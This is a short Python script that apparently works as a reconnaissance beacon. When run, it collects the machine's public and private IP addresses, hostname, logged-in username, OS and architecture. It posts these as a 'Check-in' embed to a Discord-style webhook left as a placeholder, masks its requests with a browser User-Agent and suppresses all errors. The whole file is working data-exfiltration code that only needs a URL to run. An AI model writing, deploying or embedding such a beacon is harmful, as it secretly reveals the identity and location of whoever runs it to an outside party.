import socket
import platform
import getpass
import json
import urllib.request
import urllib.error

WEBHOOK = "__WEBHOOK_HERE__"


def private_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "unknown"
    finally:
        s.close()


def public_ip():
    try:
        req = urllib.request.Request(
            "https://api.ipify.org",
            headers={"User-Agent": "Mozilla/5.0"}
        )
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.read().decode().strip()
    except Exception:
        return "unknown"


def post(payload):
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        WEBHOOK,
        data=data,
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        method="POST"
    )
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.status
    except Exception:
        return None


def main():
    info = {
        "private_ip": private_ip(),
        "public_ip": public_ip(),
        "hostname": socket.gethostname(),
        "user": getpass.getuser(),
        "os": platform.platform(),
        "arch": platform.machine(),
    }
    embed = {
        "username": "Check-in",
        "embeds": [{
            "title": "Check-in",
            "color": 0x00FF00,
            "fields": [
                {"name": "Public IP",  "value": f"`{info['public_ip']}`",  "inline": True},
                {"name": "Private IP", "value": f"`{info['private_ip']}`", "inline": True},
                {"name": "Hostname",   "value": f"`{info['hostname']}`",   "inline": True},
                {"name": "User",       "value": f"`{info['user']}`",       "inline": True},
                {"name": "OS",         "value": f"`{info['os']}`",         "inline": False},
                {"name": "Arch",       "value": f"`{info['arch']}`",       "inline": True},
            ],
        }]
    }
    post(embed)


if __name__ == "__main__":
    main()
